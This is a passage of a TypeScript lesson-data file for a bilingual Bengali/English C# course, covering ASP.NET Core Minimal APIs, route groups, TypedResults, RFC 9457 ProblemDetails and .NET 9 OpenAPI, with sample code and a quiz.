import type { LessonData } from "@/types/content";

export const CSHARP_TIER3_A_LESSONS: LessonData[] = [
  // =========================================================================
  // LESSON 19: Minimal APIs, Route Groups, ProblemDetails & OpenAPI
  // =========================================================================
  {
    slug: "dotnet-minimal-apis-openapi",
    stageId: 1,
    order: 19,
    csharpCurriculumTier: 3,
    codeMode: "csharp-only",
    title: {
      bn: "Minimal APIs, TypedResults, ProblemDetails (RFC 9457) ও OpenAPI",
      en: "Minimal APIs, TypedResults, ProblemDetails (RFC 9457) & OpenAPI",
    },
    shortTitle: {
      bn: "Minimal APIs & OpenAPI",
      en: "Minimal APIs & OpenAPI",
    },
    summary: {
      bn: "`MapGet`/`MapPost`, **Route Groups**, **`TypedResults`**, **MVC Controllers বনাম Minimal APIs**, Route Constraints, Parameter Binding (`[AsParameters]`), **Endpoint Filters**, **RFC 9457 `ProblemDetails`**, এবং .NET 9-এর বিল্ট-ইন **`AddOpenApi`/`MapOpenApi`** দিয়ে প্রোডাকশন-গ্রেড HTTP API তৈরি শেখো।",
      en: "Build production-grade HTTP APIs with `MapGet`/`MapPost`, Route Groups, `TypedResults`, Minimal APIs vs. MVC Controllers, route constraints, parameter binding (`[AsParameters]`), Endpoint Filters, RFC 9457 `ProblemDetails`, and native `AddOpenApi`/`MapOpenApi`.",
    },
    readMinutes: 18,
    difficulty: "Intermediate",
    prerequisites: ["dotnet-aspnetcore-di"],
    whyItMatters: {
      bn: "আধুনিক .NET 8/9 মাইক্রোসার্ভিস ও হাই-থ্রুপুট ব্যাকএন্ডের ডিফল্ট চয়েস হলো **Minimal APIs**। আগে প্রতিটি ছোট এন্ডপয়েন্টের জন্য কন্ট্রোলার ক্লাস, অ্যাকশন ফিল্টার আর মডেল বাইন্ডারের স্তর বানাতে হতো; এখন সরাসরি রুট পাইপলাইনে `TypedResults`, `IEndpointFilter` এবং স্ট্যান্ডার্ড `ProblemDetails` জুড়ে দিলে কম মেমোরি অ্যালোকেশনে আরও দ্রুত, টাইপ-সেইফ এবং স্বয়ংক্রিয়ভাবে ডকুমেন্টেড (OpenAPI) API তৈরি হয়।",
      en: "Minimal APIs are the modern default for high-throughput .NET 8/9 services. Instead of paying MVC Controller activation and filter-pipeline overhead for every JSON endpoint, you wire strongly-typed handlers directly onto the routing table—gaining lower allocations, compile-time `TypedResults` contracts, standardized RFC 9457 error payloads, and automatic OpenAPI specs.",
    },
    mentalModel: {
      heading: {
        bn: "Minimal API = রাউটিং টেবিলে সরাসরি বাঁধা টাইপ-সেইফ ফাংশন; MVC = কনভেনশন-ভিত্তিক ফ্যাক্টরি",
        en: "Minimal APIs Bind Strongly-Typed Functions Directly to Routes; MVC Runs a Convention Factory",
      },
      paragraphs: [
        {
          bn: "একটি HTTP রিকোয়েস্ট যখন Kestrel হয়ে ASP.NET Core মিডলওয়্যার পাইপলাইনে ঢোকে, তখন **Endpoint Routing** ইউআরএল প্যাটার্ন (`/api/v1/books/{id:int:min(1)}`) মিলিয়ে সঠিক হ্যান্ডলারটি বেছে নেয়। **MVC Controllers**-এ প্রতিটি রিকোয়েস্টে কন্ট্রোলার ইনস্ট্যান্টিয়েশন, `ModelState` ভ্যালিডেশন, ও ৫ স্তরের MVC ফিল্টার পাইপলাইন চলে। অন্যদিকে **Minimal APIs**-এ `RequestDelegateFactory` স্টার্টআপেই তোমার ল্যাম্বডা বা স্ট্যাটিক মেথডের প্যারামিটার বিশ্লেষণ করে প্রায় শূন্য-ওভারহেড ডেলিগেট তৈরি করে রাখে।",
          en: "When a request enters ASP.NET Core through Kestrel, **Endpoint Routing** matches the URL template (`/api/v1/books/{id:int:min(1)}`) to a registered endpoint. In **MVC Controllers**, dispatch triggers controller activation, `ModelState` binding, and a five-stage MVC filter pipeline. In **Minimal APIs**, `RequestDelegateFactory` compiles a lean request delegate directly around your lambda or static handler, eliminating reflection and controller boilerplate.",
        },
        {
          bn: "বড় প্রোজেক্টে `Program.cs` যেন হাজার লাইনের জঙ্গল না হয়ে যায়, সেজন্য আছে **Route Groups** (`app.MapGroup(\"/api/v1/books\")`)। একটি গ্রুপে কমন প্রিফিক্স, OpenAPI ট্যাগ (`.WithTags(\"Books\")`), অথরাইজেশন, এবং **Endpoint Filters** (`.AddEndpointFilter<T>()`) একবার জুড়ে দিলে ওই গ্রুপের সব `MapGet`/`MapPost` স্বয়ংক্রিয়ভাবে তা পেয়ে যায়।",
          en: "To keep large APIs clean instead of dumping 1,000 lines into `Program.cs`, group related routes with **Route Groups** (`app.MapGroup(\"/api/v1/books\")`). Common prefixes, OpenAPI tags (`.WithTags(\"Books\")`), authorization rules, and **Endpoint Filters** attach once to the group and automatically apply to every endpoint inside it.",
        },
        {
          bn: "রিটার্ন টাইপ হিসেবে পুরনো `IResult` (`Results.Ok(...)`) না দিয়ে **`Results<Ok<BookDto>, NotFound>`** ইউনিয়ন টাইপ ও **`TypedResults`** ব্যবহার করা প্রোডাকশন বেস্ট প্র্যাকটিস। এতে দুটি জাদু ঘটে: ১) তোমার হ্যান্ডলারকে কোনো HTTP সার্ভার ছাড়াই সাধারণ C# ইউনিট টেস্টে কল করে `Ok<BookDto>` যাচাই করা যায়, ২) .NET 9-এর `AddOpenApi()`/`MapOpenApi()` স্বয়ংক্রিয়ভাবে ২০০ ও ৪০৪ রেসপন্স স্কিমা OpenAPI JSON-এ যুক্ত করে! আর এরর হলে কাঁচা স্ট্রিং নয়, সবসময় **RFC 9457 `ProblemDetails`** (`application/problem+json`) পাঠাতে হয়।",
          en: "Returning the union type **`Results<Ok<BookDto>, NotFound>`** via **`TypedResults`** beats untyped `IResult` (`Results.Ok`) in two huge ways: handlers become directly unit-testable without reflection, and .NET 9's `AddOpenApi()` / `MapOpenApi()` automatically emits accurate 200 and 404 schemas without manual `.Produces<T>()` annotations. For errors, `AddProblemDetails()` standardizes every failure into **RFC 9457 `application/problem+json`**.",
        },
      ],
      analogy: {
        bn: "MVC Controller হলো বড় রেস্টুরেন্টের ফর্মাল ওয়েটার-ক্যাপ্টেন-কিচেন চেইন (বড় মেনু ও জটিল কনভেনশনের জন্য ভালো), আর Minimal API হলো এক্সপ্রেস কফি বার যেখানে রাউট গ্রুপ অর্ডার কাউন্টার, এন্ডপয়েন্ট ফিল্টার কোয়ালিটি চেকার, আর `TypedResults` হলো মেনুতে স্পষ্ট লেখা কাপ সাইজ ও দাম!",
        en: "Think of MVC Controllers as a full formal dining room with host, captain, and multi-stage table service, while Minimal APIs are a high-speed espresso bar: Route Groups organize counters, Endpoint Filters act as quality gates, and `TypedResults` guarantees every cup matches the printed menu (OpenAPI).",
      },
    },
    predictPuzzle: {
      prompt: {
        bn: "আগে অনুমান করো: তুমি `app.MapGet(\"/books/{id:int:min(1)}\", (int id) => TypedResults.Ok(id));` রেজিস্টার করেছো। ক্লায়েন্ট যদি `GET /books/0` বা `GET /books/abc` পাঠায়, তবে হ্যান্ডলারের ভেতরে কি কোড ঢুকবে, আর স্ট্যাটাস কোড কী আসবে (`400 Bad Request` নাকি `404 Not Found`)?",
        en: "Predict first: You register `app.MapGet(\"/books/{id:int:min(1)}\", (int id) => TypedResults.Ok(id));`. If a client requests `GET /books/0` or `GET /books/abc`, will your handler execute, and what HTTP status code returns (`400` or `404`)?",
      },
      answer: {
        bn: "হ্যান্ডলার **কখনোই চলবে না** এবং সার্ভার সরাসরি **`404 Not Found`** রিটার্ন করবে! কারণ `:int:min(1)` হলো **Route Constraint** — এটি রাউটিং ধাপেই ইউআরএল ম্যাচিং বাদ দিয়ে দেয় (ভ্যালিডেশনের জন্য `400 Bad Request` চাইলে কনস্ট্রেইন্ট না দিয়ে Endpoint Filter-এ `TypedResults.ValidationProblem` রিটার্ন করো)।",
        en: "Your handler **never runs** and ASP.NET Core returns **`404 Not Found`**! Route constraints (`:int:min(1)`) control route matching, not input validation. If you want `400 Bad Request` with a `ProblemDetails` body for `id <= 0`, omit `:min(1)` and validate inside an Endpoint Filter.",
      },
    },
    visualizerId: "dotnet-pipeline",
    visualizerIntro: {
      bn: "নিচের ASP.NET Core রিকোয়েস্ট পাইপলাইন ভিজ্যুয়ালাইজারটি দেখো: কীভাবে রিকোয়েস্ট মিডলওয়্যার পেরিয়ে রাউটিং টেবিল, Endpoint Filter, এবং সবশেষে তোমার Minimal API হ্যান্ডলারে পৌঁছে `TypedResults` বা `ProblemDetails` নিয়ে ফিরে আসে।",
      en: "Trace the ASP.NET Core request pipeline below to see how an incoming HTTP request flows through middleware, endpoint routing, endpoint filters, and your Minimal API handler before writing `TypedResults` or `ProblemDetails`.",
    },
    codeExample: {
      title: {
        bn: "সম্পূর্ণ .NET 9 Minimal API: Route Group, Endpoint Filter, TypedResults, ProblemDetails ও OpenAPI",
        en: "Complete .NET 9 Minimal API: Route Group, Endpoint Filter, TypedResults, ProblemDetails & OpenAPI",
      },
      description: {
        bn: "বইয়ের ক্যাটালগ API যেখানে `MapGroup`, `[AsParameters]` বাইন্ডিং, ভ্যালিডেশন Endpoint Filter, RFC 9457 `ProblemDetails`, ও `MapOpenApi()` একসাথে কাজ করছে।",
        en: "A complete Books API combining `MapGroup`, `[AsParameters]` binding, a validation Endpoint Filter, RFC 9457 `ProblemDetails`, and built-in `.NET 9` OpenAPI generation.",
      },
      c: {
        code: `// This lesson focuses on ASP.NET Core Minimal APIs & OpenAPI (.NET 8/9).
// In C, HTTP routing, JSON serialization, and OpenAPI docs are wired manually.
#include <stdio.h>
int main(void) {
    printf("Open the C# tab for the runnable ASP.NET Core Minimal API example.\\n");
    return 0;
}`,
        note: {
          bn: "এই লেসনটি ASP.NET Core C#-কেন্দ্রিক (`csharp-only` মোডে C ট্যাব লুকানো থাকে)।",
          en: "This lesson is ASP.NET Core C#-focused (hidden in `csharp-only` mode).",
        },
        runCmd: "gcc note.c -o note && ./note",
      },
      rust: {
        code: `// This lesson focuses on ASP.NET Core Minimal APIs & OpenAPI (.NET 8/9).
// Rust frameworks like Axum use extractors and IntoResponse similarly to TypedResults.
fn main() {
    println!("Open the C# tab for the runnable ASP.NET Core Minimal API example.");
}`,
        note: {
          bn: "এই লেসনটি ASP.NET Core C#-কেন্দ্রিক (`csharp-only` মোডে Rust ট্যাব লুকানো থাকে)।",
          en: "This lesson is ASP.NET Core C#-focused (hidden in `csharp-only` mode).",
        },
        runCmd: "rustc note.rs && ./note",
      },
      csharp: {
        code: `using System.Collections.Concurrent;
using Microsoft.AspNetCore.Http.HttpResults;
using Microsoft.AspNetCore.Mvc;

var builder = WebApplication.CreateBuilder(args);

// 1. Standard RFC 9457 ProblemDetails + built-in .NET 9 OpenAPI
builder.Services.AddProblemDetails();
builder.Services.AddOpenApi();
builder.Services.AddSingleton<BookStore>();

var app = builder.Build();

app.UseExceptionHandler();
app.UseStatusCodePages();

if (app.Environment.IsDevelopment())
{
    app.MapOpenApi(); // Serves /openapi/v1.json
}

// 2. Modular Route Group with shared prefix, tag, and Endpoint Filter
var books = app.MapGroup("/api/v1/books")
    .WithTags("Books");

books.MapGet("/", ([AsParameters] BookQuery q, BookStore store) =>
    TypedResults.Ok(store.Search(q.Author, q.Limit ?? 10)));

books.MapGet("/{id:int:min(1)}", Results<Ok<BookDto>, NotFound> (int id, BookStore store) =>
    store.Find(id) is { } book
        ? TypedResults.Ok(book)
        : TypedResults.NotFound())
    .WithName("GetBookById");

books.MapPost("/", Results<CreatedAtRoute<BookDto>, ValidationProblem> (
        CreateBookRequest req,
        BookStore store) =>
    {
        var created = store.Add(req.Title.Trim(), req.Author.Trim());
        return TypedResults.CreatedAtRoute(created, "GetBookById", new { id = created.Id });
    })
    .AddEndpointFilter<CreateBookValidationFilter>();

app.Run();

// --- Supporting types ---
public sealed record BookDto(int Id, string Title, string Author);
public sealed record CreateBookRequest(string Title, string Author);

public sealed class BookQuery
{
    [FromQuery(Name = "author")] public string? Author { get; init; }
    [FromQuery(Name = "limit")] public int? Limit { get; init; }
}

public sealed class CreateBookValidationFilter : IEndpointFilter
{
    public async ValueTask<object?> InvokeAsync(
        EndpointFilterInvocationContext context,
        EndpointFilterDelegate next)
    {
        var req = context.GetArgument<CreateBookRequest>(0);
        var errors = new Dictionary<string, string[]>();

        if (string.IsNullOrWhiteSpace(req.Title))
            errors["title"] = ["Title is required."];
        if (string.IsNullOrWhiteSpace(req.Author))
            errors["author"] = ["Author is required."];

        if (errors.Count > 0)
            return TypedResults.ValidationProblem(errors);

        return await next(context);
    }
}

public sealed class BookStore
{
    private int _nextId = 2;
    private readonly ConcurrentDictionary<int, BookDto> _items = new(new[]
    {
        KeyValuePair.Create(1, new BookDto(1, "ASP.NET Core in Action", "Andrew Lock")),
        KeyValuePair.Create(2, new BookDto(2, "CLR via C#", "Jeffrey Richter")),
    });

    public IReadOnlyList<BookDto> Search(string? author, int limit) =>
        _items.Values
            .Where(b => string.IsNullOrWhiteSpace(author) ||
                        b.Author.Contains(author, StringComparison.OrdinalIgnoreCase))
            .Take(Math.Clamp(limit, 1, 50))
            .ToList();

    public BookDto? Find(int id) => _items.GetValueOrDefault(id);

    public BookDto Add(string title, string author)
    {
        int id = Interlocked.Increment(ref _nextId);
        var book = new BookDto(id, title, author);
        _items[id] = book;
        return book;
    }
}`,
        note: {
          bn: "খেয়াল করো: `dotnet new webapi` বা `Microsoft.AspNetCore.OpenApi` প্যাকেজসহ রান করলে `/openapi/v1.json`-এ প্রতিটি রুটের `200`, `201`, `400 (ValidationProblemDetails)`, এবং `404` স্কিমা স্বয়ংক্রিয়ভাবে জেনারেট হয় — কোনো ম্যানুয়াল `.Produces<T>()` ছাড়াই!",
          en: "Notice that with `Microsoft.AspNetCore.OpenApi` installed, `/openapi/v1.json` automatically documents the `200`, `201`, `400` (ValidationProblemDetails), and `404` responses directly from the `Results<...>` union return types.",
        },
        runCmd: "dotnet run",
      },
    },
    keyTakeaways: [
      {
        title: { bn: "হাই-পারফরম্যান্স JSON API-এর জন্য Minimal APIs, কনভেনশন-ভারী অ্যাপে MVC", en: "Prefer Minimal APIs for lean JSON services; MVC for heavy convention suites" },
        detail: {
          bn: "Minimal APIs কন্ট্রোলার অ্যাক্টিভেশন ও `ModelState` ওভারহেড বাদ দিয়ে কম অ্যালোকেশনে দ্রুত চলে, আবার `MapGroup` এক্সটেনশন মেথড দিয়ে বড় অ্যাপেও সুন্দরভাবে মডুলার রাখা যায়।",
          en: "Minimal APIs avoid controller instantiation and reflection-heavy model binding, while `MapGroup` extension methods keep large codebases cleanly organized by feature.",
        },
      },
      {
        title: { bn: "`Results<Ok<T>, NotFound>` + `TypedResults` হলো গোল্ড স্ট্যান্ডার্ড", en: "`Results<Ok<T>, NotFound>` + `TypedResults` is the gold standard" },
        detail: {
          bn: "কম্পাইল-টাইম রেসপন্স কন্ট্রাক্ট, সহজ ইউনিট টেস্টিং এবং স্বয়ংক্রিয় OpenAPI মেটাডেটা — তিনটি সুবিধা একসাথে পাওয়া যায়।",
          en: "You get compile-time response contracts, effortless unit testing without reflection, and automatic OpenAPI status/schema metadata in one shot.",
        },
      },
      {
        title: { bn: "Route Constraints রাউট বেছে নেয়, ইনপুট ভ্যালিডেট করে না", en: "Route constraints disambiguate routes—they are not input validators" },
        detail: {
          bn: "`{id:int:min(1)}` না মিললে `404 Not Found` হয়; ইউজারকে স্পষ্ট `400 Bad Request` ফিল্ড-এরর দিতে চাইলে Endpoint Filter + `TypedResults.ValidationProblem` ব্যবহার করো।",
          en: "Unmatched constraints yield `404 Not Found`. When callers need actionable `400 Bad Request` field errors, validate inside an Endpoint Filter and return `ValidationProblem`.",
        },
      },
      {
        title: { bn: "সব এরর রেসপন্স RFC 9457 `ProblemDetails` ফরম্যাটে রাখো", en: "Standardize every error response on RFC 9457 `ProblemDetails`" },
        detail: {
          bn: "`AddProblemDetails()` + `UseExceptionHandler()` + `UseStatusCodePages()` চালু রাখলে আনহ্যান্ডেলড এক্সেপশন ও 404/405 এররও কনসিস্টেন্ট `application/problem+json` বডিতে যায়।",
          en: "Registering `AddProblemDetails()`, `UseExceptionHandler()`, and `UseStatusCodePages()` guarantees even unhandled 500s and framework 404s return consistent `application/problem+json`.",
        },
      },
    ],
    tradeoffs: [],
    quiz: [
      {
        id: "cs-minapi-q1",
        question: {
          bn: "Minimal API হ্যান্ডলার থেকে সাধারণ `IResult` (`Results.Ok(book)`) না রিটার্ন করে `Results<Ok<BookDto>, NotFound>` ও `TypedResults` রিটার্ন করার প্রধান সুবিধা কী?",
          en: "What is the primary advantage of returning `Results<Ok<BookDto>, NotFound>` with `TypedResults` instead of `IResult` with `Results`?",
        },
        options: [
          { bn: "`TypedResults` HTTP/3 বাধ্যতামূলক করে", en: "`TypedResults` forces HTTP/3 transport" },
          { bn: "এটি কম্পাইল-টাইম রিটার্ন টাইপ দেয় যা সরাসরি ইউনিট-টেস্টযোগ্য এবং স্বয়ংক্রিয়ভাবে OpenAPI রেসপন্স মেটাডেটা (`200`/`404`) তৈরি করে", en: "It exposes concrete compile-time return types that are directly unit-testable and automatically populate OpenAPI response metadata (`200`/`404`)" },
          { bn: "`Results.Ok` .NET 9-এ ডিলিট করে দেওয়া হয়েছে", en: "`Results.Ok` was removed in .NET 9" },
          { bn: "`TypedResults` ডেটাবেস কোয়েরি স্বয়ংক্রিয়ভাবে ক্যাশ করে", en: "`TypedResults` automatically caches database queries" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "`TypedResults` পাবলিক কংক্রিট টাইপ (`Ok<T>`, `NotFound`) রিটার্ন করে যেগুলো `IEndpointMetadataProvider` ইমপ্লিমেন্ট করে — ফলে OpenAPI জেনারেটর ও ইউনিট টেস্ট দুটোই সরাসরি স্ট্যাটাস কোড ও পেলোড টাইপ জানতে পারে।",
          en: "`TypedResults` returns public concrete types implementing `IEndpointMetadataProvider`, enabling strongly-typed assertions in unit tests and zero-boilerplate OpenAPI response schemas.",
        },
      },
      {
        id: "cs-minapi-q2",
        question: {
          bn: "একটি `GET /products?category=books&page=2` এন্ডপয়েন্টে অনেকগুলো query/header/service প্যারামিটার একসাথে একটি ক্লিন ক্লাস বা রেকর্ডে গুছিয়ে বাইন্ড করতে Minimal API-তে কোন অ্যাট্রিবিউট ব্যবহার করা হয়?",
          en: "Which attribute lets a Minimal API handler group multiple query, route, header, and DI service parameters into a single clean parameter object?",
        },
        options: [
          { bn: "`[FromBody]`", en: "`[FromBody]`" },
          { bn: "`[AsParameters]`", en: "`[AsParameters]`" },
          { bn: "`[ApiController]`", en: "`[ApiController]`" },
          { bn: "`[FromForm]`", en: "`[FromForm]`" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "`[AsParameters]` একটি স্ট্রাক্ট/রেকর্ড/ক্লাসের প্রপার্টিগুলোকে আলাদা প্যারামিটার হিসেবে আনপ্যাক করে রাউট, কুয়েরি, হেডার এবং DI কন্টেইনার থেকে বাইন্ড করে।",
          en: "`[AsParameters]` expands a type's properties into individual parameter bindings across route values, query strings, headers, and DI services.",
        },
      },
      {
        id: "cs-minapi-q3",
        question: {
          bn: "একটি Endpoint Filter (`IEndpointFilter`) এবং সাধারণ ASP.NET Core Middleware-এর মধ্যে সবচেয়ে গুরুত্বপূর্ণ পার্থক্য কী?",
          en: "What is the key architectural difference between an Endpoint Filter (`IEndpointFilter`) and global ASP.NET Core Middleware?",
        },
        options: [
          { bn: "Middleware কখনোই রেসপন্স বদলাতে পারে না", en: "Middleware can never modify responses" },
          { bn: "Endpoint Filter বাইন্ড করা প্যারামিটার (`GetArgument<T>`) ও হ্যান্ডলারের রিটার্ন অবজেক্ট অ্যাক্সেস করতে পারে এবং নির্দিষ্ট রুট বা `MapGroup`-এ লাগানো যায়", en: "Endpoint Filters run after parameter binding—giving typed access to bound handler arguments and return values—and attach cleanly to specific routes or route groups" },
          { bn: "Endpoint Filter শুধু `POST` রিকোয়েস্টেই চলে", en: "Endpoint Filters only run for `POST` requests" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "Middleware চলে রাউটিং/বাইন্ডিংয়ের আগে কাঁচা `HttpContext` নিয়ে; আর Endpoint Filter চলে প্যারামিটার বাইন্ডিংয়ের ঠিক পরে, ফলে DTO ভ্যালিডেশন, লগিং বা শর্ট-সার্কিটিং খুব সহজে করা যায়।",
          en: "Middleware operates on raw `HttpContext` streams, whereas Endpoint Filters intercept right around handler invocation with strongly-typed arguments already bound.",
        },
      },
      {
        id: "cs-minapi-q4",
        question: {
          bn: "RFC 9457 `ProblemDetails` (`application/problem+json`) ব্যবহারের মূল উদ্দেশ্য কী?",
          en: "Why should ASP.NET Core APIs return RFC 9457 `ProblemDetails` (`application/problem+json`) for errors?",
        },
        options: [
          { bn: "ক্লায়েন্টকে সার্ভারের সম্পূর্ণ C# স্ট্যাক ট্রেস দেখানো", en: "To expose full C# server stack traces to public clients" },
          { bn: "সব API এররের জন্য একটি মেশিন-রিডেবল স্ট্যান্ডার্ড JSON কাঠামো (`type`, `title`, `status`, `detail`, `errors`) দেওয়া যাতে ক্লায়েন্টরা একইভাবে এরর হ্যান্ডল করতে পারে", en: "To provide a consistent, machine-readable standard JSON schema (`type`, `title`, `status`, `detail`, `errors`) across all error responses" },
          { bn: "শুধুমাত্র XML ফরম্যাটে এরর পাঠানো", en: "To force XML error payloads" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "প্রতিটি এন্ডপয়েন্ট আলাদা আলাদা এরর ফরম্যাট (`{msg}`, `{err}`, প্লেইন টেক্সট) পাঠালে ফ্রন্টএন্ড/মোবাইল ক্লায়েন্ট ভেঙে পড়ে। RFC 9457 `ProblemDetails` ইউনিফাইড স্ট্যান্ডার্ড দেয়।",
          en: "RFC 9457 eliminates ad-hoc error JSON shapes by defining universal fields (`type`, `title`, `status`, `detail`, `instance`) plus extension members like `errors`.",
        },
      },
      {
        id: "cs-minapi-q5",
        question: {
          bn: ".NET 9-এ থার্ড-পার্টি Swashbuckle ছাড়াই বিল্ট-ইনভাবে `/openapi/v1.json` ডকুমেন্ট তৈরি ও এক্সপোজ করতে কোন দুটি মেথড কল করতে হয়?",
          en: "In .NET 9, which two built-in calls register and expose the native `/openapi/v1.json` OpenAPI document without requiring Swashbuckle?",
        },
        options: [
          { bn: "`builder.Services.AddSwaggerGen()` এবং `app.UseSwaggerUI()`", en: "`builder.Services.AddSwaggerGen()` and `app.UseSwaggerUI()`" },
          { bn: "`builder.Services.AddOpenApi()` এবং `app.MapOpenApi()`", en: "`builder.Services.AddOpenApi()` and `app.MapOpenApi()`" },
          { bn: "`builder.Services.AddEndpointsApiExplorer()` এবং `app.MapControllers()`", en: "`builder.Services.AddEndpointsApiExplorer()` and `app.MapControllers()`" },
        ],
        correctIndex: 1,
        explanation: {
          bn: ".NET 9-এর `Microsoft.AspNetCore.OpenApi` প্যাকেজ `AddOpenApi()` ও `MapOpenApi()` প্রদান করে, যা সরাসরি OpenAPI JSON ডকুমেন্ট সার্ভ করে (এবং চাইলে Scalar বা Swagger UI-এর সাথে যুক্ত করা যায়)।",
          en: "`Microsoft.AspNetCore.OpenApi` introduces `builder.Services.AddOpenApi()` and `app.MapOpenApi()`, natively generating the OpenAPI document from endpoint metadata.",
        },
      },
    ],
    furtherReading: [
      {
        title: "Minimal APIs Overview",
        author: "Microsoft Learn",
        section: { bn: "Route handlers, parameter binding & TypedResults", en: "Route handlers, parameter binding & TypedResults" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/fundamentals/minimal-apis/overview",
      },
      {
        title: "Filters in Minimal API Apps",
        author: "Microsoft Learn",
        section: { bn: "IEndpointFilter & Route Groups", en: "IEndpointFilter & Route Groups" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/fundamentals/minimal-apis/min-api-filters",
      },
      {
        title: "Handle Errors in ASP.NET Core APIs (ProblemDetails)",
        author: "Microsoft Learn",
        section: { bn: "RFC 9457 ProblemDetails service & UseExceptionHandler", en: "RFC 9457 ProblemDetails service & UseExceptionHandler" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/fundamentals/error-handling-api",
      },
      {
        title: "Generate OpenAPI Documents in ASP.NET Core",
        author: "Microsoft Learn",
        section: { bn: "AddOpenApi and MapOpenApi in .NET 9", en: "AddOpenApi and MapOpenApi in .NET 9" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/fundamentals/openapi/aspnetcore-openapi",
      },
    ],
    deepChapter: {
      primer: {
        title: {
          bn: "Minimal API আর্কিটেকচারের ৫টি মূল স্তম্ভ",
          en: "5 Core Building Blocks of Modern Minimal APIs",
        },
        intro: {
          bn: "একটি ক্লিন, টেস্টযোগ্য ও প্রোডাকশন-রেডি ASP.NET Core API তৈরি করতে নিচের ৫টি কনসেপ্ট একসাথে কাজ করে।",
          en: "These five primitives work together to keep Minimal APIs maintainable, type-safe, and self-documenting at scale.",
        },
        terms: [
          {
            term: "Route Group (`MapGroup`)",
            meaning: {
              bn: "একই রিসোর্সের সব এন্ডপয়েন্টের জন্য কমন URL প্রিফিক্স, ট্যাগ, অথরাইজেশন ও ফিল্টার শেয়ার করার কন্টেইনার।",
              en: "A composable route builder that shares a URL prefix, OpenAPI tags, auth policies, and endpoint filters across related endpoints.",
            },
          },
          {
            term: "`TypedResults` & `Results<T1, T2>`",
            meaning: {
              bn: "স্ট্রংলি-টাইপড HTTP রেসপন্স ইউনিয়ন যা কম্পাইল-টাইম সেফটি, সহজ ইউনিট টেস্ট এবং স্বয়ংক্রিয় OpenAPI স্কিমা দেয়।",
              en: "Strongly-typed response union types providing compile-time guarantees, direct unit testability, and automatic OpenAPI metadata.",
            },
          },
          {
            term: "Parameter Binding & `[AsParameters]`",
            meaning: {
              bn: "Route, Query, Header, JSON Body ও DI Container থেকে স্বয়ংক্রিয়ভাবে হ্যান্ডলারের প্যারামিটার পূরণ করার প্রক্রিয়া।",
              en: "Automatic extraction of handler arguments from route values, query strings, headers, JSON bodies, and DI—groupable via `[AsParameters]`.",
            },
          },
          {
            term: "Endpoint Filter (`IEndpointFilter`)",
            meaning: {
              bn: "হ্যান্ডলার রান হওয়ার ঠিক আগে/পরে চলা হালকা ইন্টারসেপ্টর (ভ্যালিডেশন, অডিট লগিং বা শর্ট-সার্কিটিংয়ের জন্য)।",
              en: "A lightweight interceptor wrapping endpoint execution with access to bound arguments and return results.",
            },
          },
          {
            term: "ProblemDetails (RFC 9457)",
            meaning: {
              bn: "`application/problem+json` ফরম্যাটে স্ট্যান্ডার্ড API এরর রেসপন্স (`type`, `title`, `status`, `detail`, `errors`)।",
              en: "The IETF standard `application/problem+json` schema for uniform machine-readable HTTP API errors.",
            },
          },
        ],
      },
      naiveExample: {
        heading: {
          bn: "নবিশ ভুল: অসংগঠিত রুট, আনটাইপড `Results` এবং কাঁচা এরর স্ট্রিং",
          en: "Naive Approach: Flat Routes, Untyped `Results` & Ad-Hoc Error Strings",
        },
        intro: {
          bn: "শুরুতে অনেকেই সব এন্ডপয়েন্ট `Program.cs`-এ ফ্ল্যাটভাবে লিখে কাঁচা স্ট্রিং বা `Results.BadRequest(\"...\")` রিটার্ন করে। এতে কোড বড় হলে মেইনটেইন করা কঠিন হয়, OpenAPI স্কিমা ফাঁকা থাকে, আর ক্লায়েন্টরা ভিন্ন ভিন্ন এরর ফরম্যাট সামলাতে হিমশিম খায়।",
          en: "Dumping flat routes into `Program.cs` with untyped `Results` and plain-text error strings quickly turns into unmaintainable spaghetti with blank OpenAPI schemas and inconsistent error responses.",
        },
        lang: "csharp",
        code: `// Naive handler returning untyped IResult with ad-hoc plain-text errors
static IResult GetBookNaive(string id, Dictionary<int, string> db)
{
    if (!int.TryParse(id, out int parsed) || parsed <= 0)
        return Results.BadRequest("bad id!"); // Plain text, not ProblemDetails!

    if (!db.TryGetValue(parsed, out var title))
        return Results.NotFound("nope");      // OpenAPI has NO schema for this!

    return Results.Ok(new { id = parsed, title });
}

var db = new Dictionary<int, string> { [1] = "ASP.NET Core in Action" };
Console.WriteLine(GetBookNaive("0", db).GetType().Name);
Console.WriteLine(GetBookNaive("1", db).GetType().Name);`,
        output: `BadRequest\`1
Ok\`1`,
        whyItFailed: [
          {
            bn: "রিটার্ন টাইপ `IResult` হওয়ায় `GetBookNaive`-এর সিগনেচার দেখে OpenAPI জেনারেটর বা কম্পাইলার জানতেই পারে না যে এখান থেকে `200`, `400`, নাকি `404` আসতে পারে!",
            en: "Because the return type is opaque `IResult`, neither the compiler nor OpenAPI knows the response codes or payload DTO shapes.",
          },
          {
            bn: "`BadRequest(\"bad id!\")` এবং `NotFound(\"nope\")` কাঁচা স্ট্রিং পাঠায় — RFC 9457 `ProblemDetails` না হওয়ায় ফ্রন্টএন্ড জেনেরিক এরর পার্সার বানাতে পারে না।",
            en: "Returning ad-hoc plain strings breaks clients expecting standard RFC 9457 `application/problem+json` fields.",
          },
          {
            bn: "প্রতিটি হ্যান্ডলারে ম্যানুয়াল পার্সিং ও ভ্যালিডেশন কপি-পেস্ট করতে হয়, যা Route Constraints ও Endpoint Filters দিয়ে একবারেই সমাধান করা যেত।",
            en: "Manual parsing and validation get duplicated in every handler instead of being centralized in route constraints and endpoint filters.",
          },
        ],
      },
      microSteps: [
        {
          stepTitle: {
            bn: "ধাপ ১: Route Groups + Route Constraints দিয়ে মডুলার স্ট্রাকচার",
            en: "Step 1: Modularizing With Route Groups & Route Constraints",
          },
          explain: {
            bn: "একটি এক্সটেনশন মেথডের ভেতরে `MapGroup(\"/api/v1/orders\")` বানিয়ে কমন প্রিফিক্স, OpenAPI ট্যাগ এবং `{id:int:min(1)}` কনস্ট্রেইন্ট যুক্ত করো।",
            en: "Encapsulate endpoints in an extension method using `MapGroup` for shared prefixes/tags and apply typed route constraints.",
          },
          lang: "csharp",
          code: `using Microsoft.AspNetCore.Http.HttpResults;

